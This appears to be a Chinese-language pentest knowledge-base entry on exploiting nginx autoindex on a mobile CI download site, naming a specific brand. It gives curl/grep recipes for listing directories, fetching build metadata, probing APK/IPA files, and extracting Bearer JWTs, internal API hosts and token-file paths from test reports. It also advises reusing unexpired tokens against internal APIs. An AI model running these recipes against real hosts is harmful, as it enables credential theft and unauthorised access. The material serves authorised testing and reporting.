# nginx autoindex 暴露移动端 CI 分发目录 → 构建产物 + 测试报告泄露

## 一、适用面与前置条件
- 目标有一个对外分发的构建站点（`download*` / `app*` / `pkg*` / 内部子域），常见形态：根路径 302 到某个目录（如 `/tiger/`），该目录开启 nginx `autoindex on`。
- 目录里通常并存：**构建产物**（`app-prod-release.apk` / `.aab` / `BitradeX.ipa`）、**history/ 历史构建**（每次构建一个时间戳目录）、**构建元数据**（`meta_android.json` / `meta_ios.json`）、**自动化测试工程与报告**（`*-api-automation/reports/<env>_<ts>/output.xml`、`log.html`）。
- 前置仅需出网，**无需任何凭据、Cookie、Referer**（本次主机为公网 AWS EC2）。
- 关键前提：构建机把 CI 工作目录或报告目录直接挂成 Web 根/子目录，且未加 `auth_basic`、未禁 `autoindex`。

## 二、判据（三条同时成立才算数）
1. `GET /` 返回 **302** 且 `Location` 指向分发目录（如 `/tiger/`）；
2. `GET /tiger/` 返回 **200**，`Content-Type: text/html`，body 含 `<title>Index of /tiger/</title>`，并列有子目录与文件链接；
3. 目录内任一文件 `GET`/`HEAD` 返回 **200** 且 `Content-Length` 与真实包体量级一致（几百 MB 的 APK 不可能“秒回 200 空 body”）。

> **只看状态码会假阳性**：静态托管/SPA 回落常把任意路径返回 200 + index.html。判据必须认 `Index of` 标题与 autoindex 链接结构。

## 三、复现步骤（含真实回显形态）

### 1) 根路径与分发目录
```bash
T=https://download-app.<internal-domain>
curl -sk --noproxy '*' -D- -o /dev/null "$T/" | head -20
# HTTP/1.1 302 Moved Temporarily
# Server: nginx/1.28.0
# Location: https://download-app.<internal-domain>/tiger/

curl -sk --noproxy '*' "$T/tiger/" -o tiger.html -D headers.txt
# HTTP/1.1 200 OK
# Access-Control-Allow-Origin: *
# <title>Index of /tiger/</title>
# <a href="bitradex-api-automation/">bitradex-api-automation/</a>
# <a href="history/">history/</a>
# <a href="install.html">install.html</a>
grep -oE 'href="[^"]+"' tiger.html
```
`install.html` 的页面标题（如「<品牌> 安装包扫码历史」）是**域名归属**的直接证据之一。

### 2) 递归列目录（优先非“产品名”目录）
```bash
for d in history/ bitradex-api-automation/; do
  echo "== $d"
  curl -sk --noproxy '*' "$T/tiger/$d" | grep -oE 'href="[^"]+"' | sed 's/href=//'
done
```
`history/` 下每次构建一个 `YYYYMMDDHHMMSS/`，`latest` 一般是指向最新构建的符号链接目录。

### 3) 构建元数据（自证归属 + 泄露分支/提交/开发者）
```bash
curl -sk --noproxy '*' "$T/tiger/history/latest/meta_android.json"
```
真实回显形态：
```json
{"appName":"BitradeX","versionMain":"1.3.1","buildNumber":"2026072601",
 "jenkinsBuildNumber":"357","gitCommit":"b6bea2b3","gitAuthor":"<dev>",
 "gitMessage":"feat:…","branch":"feature/<dev>/stock_contracts",
 "copyright":"BitradeX 2025"}
```
价值：`appName`/`copyright` 证明主体归属；`branch`/`gitCommit`/`gitAuthor` 给出仓库结构与开发者账号（可去 GitHub 撞同名仓库）。

### 4) 构建产物：只验可下载，不整包拉取
```bash
for f in app-prod-release.apk app-prod-release.aab BitradeX.ipa; do
  curl -sk --noproxy '*' -I "$T/tiger/history/latest/$f" | grep -iE '^(HTTP|Content-Length|Content-Type)'
done
# HTTP/1.1 200 OK ; Content-Length: 264787536   (.apk)
# HTTP/1.1 200 OK ; Content-Length: 212548865   (.aab)
# HTTP/1.1 200 OK ; Content-Length: 110554829   (.ipa)
```
APK/IPA 本质是 zip，**不要下整包**：用 HTTP Range 只抽 `AndroidManifest.xml` / `classes*.dex` / `assets/` / `Payload/*.app/Info.plist`，做端点与密钥提取（通用手法见 KB #98）。

### 5) 测试报告：本条最有价值的一段
```bash
R="$T/tiger/<proj>-api-automation/reports/<env>_<YYYYMMDD_HHMMSS>"
curl -sk --noproxy '*' "$R/output.xml" -o out.xml -w '%{http_code} %{size_download}\n'
# 200 698824

# 明文 Authorization / JWT
grep -aoE 'Bearer [A-Za-z0-9._-]{20,}' out.xml | sort -u | head
# authorization': 'Bearer eyJhbGciOiJSUzI1NiJ9.<payload>.<sig>'

# 内部 API 主机清单（按出现次数排序）
grep -aoE 'https?://[A-Za-z0-9._:-]+' out.xml | sed -E 's#(https?://[^/]+).*#\1#' \
  | sort | uniq -c | sort -rn | head -20
# 390  https://app.<brand>.mobi
#  26  https://app.<brand>-test.com

# Jenkins / 开发机绝对路径 + token 文件名
grep -aoE '/(Users|home|var/jenkins_home|opt)/[^"'"'"' <>]+' out.xml | sort -u | head -30
# /Users/<dev>/.jenkins/workspace/<proj>-api-automation/.<brand>_tokens_prod.json
# /Users/<dev>/.<brand>_tokens.json
```

### 6) JWT 先判有效期，再决定能不能当凭据
```bash
python3 - <<'PY'
import base64, json, time
t = "<粘贴 JWT>"
p = t.split('.')[1]; p += '=' * (-len(p) % 4)
c = json.loads(base64.urlsafe_b64decode(p))
print(c)
print("expired" if c.get("exp", 0) < time.time() else "VALID")
PY
```
本次 payload 形态：`{"accountId":"<uid>","sub":"<邮箱>","exp":1778941146}`，`exp` 已过 ⇒ **只报信息泄露，禁止写成账号接管**。若未过期，直接拿该 token 打报告里出现的内部 API，按真实回显另立 finding。

## 四、报告怎么写（价值排序）
1. **内部域名坐实**：`appName`/`copyright`/`install.html` 标题 → 该域确属目标主体的内部/CI 资产（很多资产测绘把 `noah-inc.work` 这类域当“无关域名”漏掉）。
2. **CI 结构坐标**：Jenkins workspace 路径、`jenkinsBuildNumber`、token 文件命名（`.<brand>_tokens_prod.json`）→ 供应链/内网攻击的明确落点。
3. **内部 API 地图**：报告里 `app.<brand>.mobi` / `app.<brand>-test.com` 的出现次数即接口覆盖面，可直接列为后续测试资产。
4. **构建产物**：生产包可下载本身即供应链风险（可做二次打包/逆向），但**不做投毒验证前不要写“可篡改”**。
5. 开发者账号（`gitAuthor`）只作为线索，报告中脱敏。

## 五、失败/误判的常见原因
- **只返回 302 就判死**：必须 `-L` 跟到分发目录；有的站点根 301（补斜杠）再 302。
- **200 但是 SPA index.html**：不是目录浏览；判据认 `<title>Index of`。
- **403 Forbidden**：`autoindex off` 或 `location` deny；仍可尝试已知文件名直取（`history/latest/…`、`meta_android.json`），autoindex 关 ≠ 文件不可读。
- **目录能列但文件 404**：符号链接失效（`latest` 指向已清理构建），改用具体时间戳目录。
- **output.xml 太大/被截断**：用 `curl -r` Range 分段，或只 grep 不落全量；`log.html` 是同样内容的 HTML 版，二选一即可。
- **本机代理污染结论**：CI 域常被中间层劫持/改写，一律 `curl --noproxy '*'`；有 CDN 前置时用 `--resolve <host>:443:<origin-ip>` 固定源站。
- **JWT 过期仍当漏洞**：务必解 `exp`；过期 token 只能证明“曾泄露”，不能证明可登录。

## 六、纪律
只做目录列举 + 单个文件 HEAD/Range 验证，不批量下载构建产物、不外传报告中的业务数据；JWT、token 文件内容、开发者个人标识一律脱敏后再入报告与知识库。
